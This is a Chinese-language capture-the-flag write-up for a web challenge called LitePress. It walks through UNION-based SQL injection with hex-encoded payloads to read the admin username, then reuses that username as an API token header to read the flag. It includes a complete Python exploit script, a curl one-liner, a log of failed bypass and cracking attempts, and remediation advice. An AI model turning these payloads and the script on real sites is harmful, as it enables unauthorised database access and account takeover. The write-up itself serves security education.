# ISCTF 2026 — Web「LitePress」Writeup

## Flag

```
ISCTF{395e449fee174f23457707d263ce4c9a}
```

## 题面

> 超级好用的 LitePress 系统，你们可千万别把它玩坏了哟！！！
>
> 目标：拿到后台配置里的 flag。

分值 999（原 1000，动态衰减）/ hard / 14 解 / 作者 kivvs，无附件。题面额外给了三条提示：

- 站点自带前端与一套 `lp-json/lp/v2` 风格的 REST API；
- API 支持「批量聚合请求」，子请求可嵌套；
- **管理员用户名在运行时随机生成，前台不展示**。

第三条是解题的钥匙：它明说了「用户名」这个字段是本次的目标物，而不是密码。

## 信息收集

### 指纹与站点地图

响应头只有 `X-Powered-By: PHP/7.4.33`，无框架特征。`/healthz` 自报版本：

```json
{"status":"ok","app":"LitePress","version":"1.4.2","posts":6,"time":"..."}
```

`/about` 页脚写着「轻量级内容管理 / 博客引擎 · 原创实现，与 WordPress 无继承关系」——明确否掉了「按 WP 打」这条路（名字像 WP，代码不是 WP）。

存活页面：

| 路径 | 说明 |
|---|---|
| `/`、`/?p=1..6` | 文章列表 / 详情 |
| `/?tag=<tag>` | 标签筛选 —— **注入点** |
| `/search?q=`、`/archive?year=` | 检索 / 归档 |
| `/admin` | 后台（未登录显示「请先 登录 后访问后台」） |
| `/login` | 登录表单（`user_login` / `user_pass`） |
| `/docs` | REST API 文档 |
| `/export?type=json\|csv`、`/feed`、`/rss`、`/sitemap.xml`、`/healthz` | 导出与订阅 |
| `/tools/hash?algo=&s=` | 在线摘要工具 |
| `/contact` | 留言板 |

`/robots.txt` 只是惯例性 Disallow，没有额外信息。全站**没有任何 JS/CSS 文件**，纯服务端渲染，客户端拿不到凭据线索。

### REST API 文档（`/docs`）

基路径 `/lp-json/lp/v2`：

| 路由 | 参数 | 备注 |
|---|---|---|
| `GET /ping` | `echo` | 连通性探测，回显 |
| `GET /tags` | `per_page` | |
| `GET /posts` | `per_page`、`omit` | omit 为排除的文章 ID |
| `GET /search` | `q` | 关键词检索 |
| `GET /byids` | `ids` | |
| `GET /archive` | `year` | |
| `POST /batch` | `requests` | 聚合端点，子请求可嵌套 |
| `GET /admin/stats` | `secret` | 需凭据 |
| `GET /admin/options` | — | 需凭据 |

文档结尾有一句关键描述：

> 聚合端点用于减少往返，子请求之间彼此独立，任一条子请求解析失败不会影响其余子请求的结果。

这句话和实测**不符**（见附录），是出题人刻意留下的诱饵，把人往「batch 错配」方向带。而正文里那句「注意聚合分发时请求与处理器的对应关系」（藏在第 6 篇《后台批量操作实现笔记》里）也是同一个诱饵。

## 漏洞一：标签页 SQL 注入 → 读出管理员用户名

### 发现

`/?tag=` 的值被直接拼进了 SQL。传一个单引号就把栈打出来了：

```
GET /?tag=php%27

Fatal error: Uncaught PDOException: SQLSTATE[HY000]: General error: 1
near "php": syntax error in /app/src/db/Database.php:32
Stack trace:
#0 /app/src/db/Database.php(32): PDO->query('SELECT id, titl...')
#1 /app/src/Theme.php(162): C5->query('SELECT id, titl...')
#2 /app/src/Theme.php(83): C7->m3('php'')
#3 /app/src/index.php(117): C7->m0()
```

报错信息同时泄漏了三件事：**绝对路径**（`/app/src/...`）、**调用栈**（类名被混淆成 `C5`/`C7`，方法名 `m0`/`m3`），以及**SQL 是 `PDO->query()` 直接执行的**——`PDO::query()` 不支持参数绑定，这就是注入能成立的根因。

注意报错文本是 `near "php"` 而不是 `near "'php'"`：单引号在进入 SQL 前就被中间件剥掉了。

### 模板还原

逐步探边得到完整模板：

```sql
SELECT id, title, ... FROM posts WHERE tags LIKE '%' <TAG> '%' ORDER BY id DESC
```

验证：

| 请求 | 现象 | 结论 |
|---|---|---|
| `?tag=or` | 6 篇全出 | 裸表达式可控 |
| `?tag=and` | 0 篇 | 同上 |
| `?tag="` | `unrecognized token: "\"'%' ORDER BY id DESC"` | 泄漏了后半段 `'%' ORDER BY id DESC` |
| `?tag=1` | `near "1": syntax error` | 数值被当成标识符 |

### 绕过单引号过滤

所有字符串字面量都不能用单引号，只能走 `0x...` 十六进制或 `char()`。

列数是 6：

```bash
# 6 列 → 正常
?tag=and 1=2 union select 1,2,3,4,5,6-- -

# 5 列 / 7 列 → 报错
SELECTs to the left and right of UNION do not have the same number of result columns
```

输出的落点：**第 1 列渲染进文章链接 `<a href="/?p=VALUE">`，第 2 列渲染成标题**。所以只要读第 1 列即可。

### 读库

用 `and 1=2` 让原查询结果为空，UNION 行成为唯一一行：

```sql
?tag=and 1=2 union select (select user_login from admins limit 1),0x4D4B,3,4,5,6-- -
```

拿到的 `user_login` 直接出现在原文里。为了拿准确字节，外面套一层 `hex()`：

```python
payload = "and 1=2 union select hex((select user_login from admins limit 1)),0x4D4B,3,4,5,6-- -"
# → 61646d5f376635396266  →  adm_7f59bf
```

顺手把整库拖了出来（`sqlite_master` 只有 4 张表，全量 dump 后确认**库里没有任何 flag**）：

```
posts(id, title, slug, content, author, tags, created_at)      6 行
comments(id, post_id, author, body, created_at)                4 行
tags(id, name)                                                 6 行
admins(id, user_login, user_pass)                              1 行
```

```
user_login = adm_7f59bf
user_pass  = $2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG
```

bcrypt cost 10。跑了 22 万条常见口令 + 变形，**未命中**——密码不是弱口令，这条路走不通。

flag 不在库里，说明它在 `/app` 的配置文件里，而后台接口 `admin/options` 就是读这份配置的。

### 另外两个同源注入点

顺手扫了 16 个 endpoint × 59 个参数名 × 9 类载荷（8496 组），只有 3 处报错，全是 raw 拼接：

| 位置 | 模板 | 单引号是否被剥 |
|---|---|---|
| `/?tag=` | `tags LIKE '%' <TAG> '%'` | **是**（必须用 hex） |
| `/posts?omit=` | `id NOT IN ( <OMIT> )` | 否（括号内直出） |
| `/search?q=` | `title LIKE '%' <Q> '%'` | 是 |

`byids` 的 `ids` 和 `archive` 的 `year` 都做了强整数归一，`per_page` 干脆被丢弃，三者不可注入。

## 漏洞二：`X-LP-Token` 认证设计缺陷 → 直接读后台配置

### 现象

`/admin/options` 和 `/admin/stats` 不带凭据时：

```json
HTTP/1.1 403
{"code":"rest_forbidden","message":"Sorry, you are not allowed to do that."}
```

`/admin` 这个 HTML 页只认 cookie `lp_auth === '1'`（字符串严格相等，`true`/`admin` 都不行），但那个页面上除了「文章总数：6 / 评论总数：4」什么都没有，是个空壳。真正有数据的是 REST 路由，而 REST 路由**完全不看**那个 cookie。

### 关键一步

既然题面强调「管理员用户名随机生成、前台不展示」，那就把用户名当凭据喂进去试试。枚举了一组自定义头名，`X-LP-Token` 一击命中：

```http
GET /lp-json/lp/v2/admin/options HTTP/1.1
Host: 110.42.47.164:32092
X-LP-Token: adm_7f59bf
```

```json
HTTP/1.1 200
{"site":"LitePress","version":"1.4.2","flag":"ISCTF{395e449fee174f23457707d263ce4c9a}"}
```

直连即可，**不需要 batch**。

### 比对规则

| 传入值 | 结果 |
|---|---|
| `adm_7f59bf` | 200 |
| `ADM_7F59BF` | 200 |
| `AdM_7f59Bf` | 200 |
| ` adm_7f59bf` / `adm_7f59bf ` / `  adm_7f59bf  ` | 200 |
| `\tadm_7f59bf` / `adm_7f59bf\t` | 200 |
| `adm_7f59bf\r\n` | 200 |
| `adm_7f59b` / `adm_7f59bfx` / `adm_000000` | 403 |
| bcrypt 原文、`7f59bf`、`md5(user_login)`、`admin`、`1`、空 | 403 |

规律很清楚：大小写不敏感 + 两端 trim，但不是子串匹配（多一个字符就 403）。据此推测实现是 `strcasecmp(trim($token), $admin['user_login']) == 0`。

这就是漏洞本体：**后台把「用户名」当成了 API 令牌来做凭据比对**。用户名本该是公开的标识符（登录页就能枚举，甚至本案里 `/stats` 的作者分布都写着 `admin 3`），把它当密钥等于没有密钥。

题面那句「管理员用户名在运行时随机生成，前台不展示」正是为了不让你一眼看到 `adm_7f59bf`，但它锁不住——**SQL 注入能把它读出来**。两道锁串在一起才是完整攻击链。

### 附带确认

- `/admin/stats` 不吃这个头，也不吃 `?secret=`（试了 `1`/`litepress`/`ISCTF`/用户名等），始终 403。它是另一套判定，但 flag 只在 `admin/options` 里，不影响。
- 头名大小写任意（HTTP 规范如此），但必须带 `X-LP-` 前缀：`X_LP_TOKEN`、`Lp-Token`、`X-LP-Auth` 全部 403。

## 完整利用

```python
import re
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
ROW_RE = re.compile(r'<a href="/\?p=([^"]*)"[^>]*>(.*?)</a>', re.S)

s = requests.Session()

# 1) SQL 注入读管理员用户名（单引号被过滤，先用 hex() 包一层）
payload = "and 1=2 union select hex((select user_login from admins limit 1)),0x4D4B,3,4,5,6-- -"
r = s.get(BASE + "/", params={"tag": payload}, headers=UA, timeout=20)
user_login = bytes.fromhex(ROW_RE.findall(r.text)[0][0]).decode()
print("user_login =", user_login)          # adm_7f59bf

# 2) 用户名当 API token
r = s.get(BASE + "/lp-json/lp/v2/admin/options",
          headers={**UA, "X-LP-Token": user_login}, timeout=20)
print(r.text)
print("FLAG =", re.search(r"ISCTF\{[^}]+\}", r.text).group(0))
```

输出：

```
user_login = adm_7f59bf
{"site":"LitePress","version":"1.4.2","flag":"ISCTF{395e449fee174f23457707d263ce4c9a}"}
FLAG = ISCTF{395e449fee174f23457707d263ce4c9a}
```

一行 curl 版：

```bash
curl -s 'http://TARGET/lp-json/lp/v2/admin/options' -H 'X-LP-Token: adm_7f59bf'
```

## 附录：走过的弯路

这些方向都试穿了，记下来免得后人重踩。出题人埋了两处诱饵，都在这张表里。

### 诱饵一：batch 错配

`/docs` 说「子请求彼此独立、失败不影响其余」，`/about` 说「分发前对请求与处理器的对应关系做**断言校验**，避免错配」，第 6 篇正文说「注意聚合分发时请求与处理器的对应关系」。三处都在指同一个点，实际行为却和文档相反：

```json
{"requests":[{"path":"bad"},
             {"path":"/lp-json/lp/v2/ping"},
             {"path":"/lp-json/lp/v2/admin/options"}]}
```

```
[400 parse_path_failed] [200 {"message":"pong"}] [500 rest_no_handler]
```

机制是：解析成功的子请求按顺序压入 handler 队列；响应槽 i 执行队列第 i 个 handler；队列耗尽即 `rest_no_handler`。所以**一条解析失败会让后面整体左移一位**：

| 请求序列 | 结果 |
|---|---|
| `[bad, ADM, PING]` | 400 \| **200 pong** \| 500 ← ADM 槽位跑了 ping handler |
| `[bad, PING, ADM]` | 400 \| **403** \| 500 ← PING 槽位跑了 admin handler |
| `[bad, ADM, TAGS]` | 400 \| 200（6 篇）\| 500 |

结论：错配**只能让 admin 请求去跑公开 handler**（丢了鉴权，但那条请求本来就没有数据可取），**永远无法让公开请求去跑 admin handler**——因为左移只会让 admin handler 更晚被执行，而它是队列里的最后一个。即便真错配上了，`403` 也是在 handler 内部抛的，与请求路径无关。

**这条路是纯诱饵。**

### 诱饵二：`secret` 参数

文档把 `admin/stats` 的参数写成 `secret`，看起来像"传对就放行"的后门。实测 183 个候选值（`litepress`/`ISCTF`/`blueshark`/`kivvs`/`adm_7f59bf`/bcrypt 原文/上述的 md5·sha1·sha256·base64/拼接组合）+ SQL 注入式（`1' or '1'='1`、`1 or 1=1`、`%`、`*`）**全部 403**。`secret` 不是认证旁路。

### 其他排除项

| 方向 | 结论 |
|---|---|
| 登录爆破 | 22.8 万条候选（手工字典 + zxcvbn 30000 词 + 变形），bcrypt cost 10 跑完 **NOT FOUND** |
| 登录 SQL 注入 | `user_login` / `user_pass` 均走参数绑定，无注入 |
| 用户枚举 | 未知用户与 `adm_7f59bf` 的失败响应字节完全一致 |
| LFI | 16.7k 路径目录爆破、`/admin` 26 参数 × 21 载荷、静态目录 8 前缀 × 16 变形，**零命中** |
| 动态函数调用 | `/tools/hash` 的 `algo` 是白名单（md5/sha1/sha256/sha512/crc32/crc32b/fnv1a64/adler32），54 个函数名候选全退回 sha256 |
| SQLi 提权 | sqlite 3.34.1 编译选项无 `readfile`/`load_extension`/`fts3_tokenizer`，只能读那 4 张表 |
| 路由爆破 | 16771 条路径只有 19 个已知页；`/api` 只是 `/docs` 的别名（md5 相同） |
| 鉴权旁路 | cookie（21 名 × 12 值 × 540 组）、query、header、body、子请求参数、HTTP Basic 全灭 |
| 图片隐写 | 4 个 PNG 的 `caBX` chunk 是 ChatGPT 写入的 C2PA 溯源元数据，不是 flag；IEND 后 0 字节 |
| SSTI | 15 种模板语法在 `?tag=` 上只触发 SQL 报错，无回显 |

## 修复建议

1. **别把用户名当令牌。** 用服务端签发的、与用户身份无关的随机 token（或登录后的 session id / JWT），并做常量时间比较。当前的 `strcasecmp` 还额外引入了"大小写不敏感"这一层弱化。
2. **`PDO::query()` 换成预处理。** `tag` / `omit` / `q` 三处全部改 `prepare()` + `execute([...])`，并关掉 `display_errors`（当前 PHP 把完整调用栈和绝对路径打给了客户端）。
3. **凭据校验要在路由分发之前完成，且与 handler 解耦。** batch 的 handler 队列与请求数组不同步是真 bug，即使这次没被利用成功，也应该修。
4. **`/admin` 的 `lp_auth=1` 是个纯客户端的字符串比较**，等于没有鉴权——虽然它后面没有数据，但泄露了「后台鉴权做得随意」这个信号。
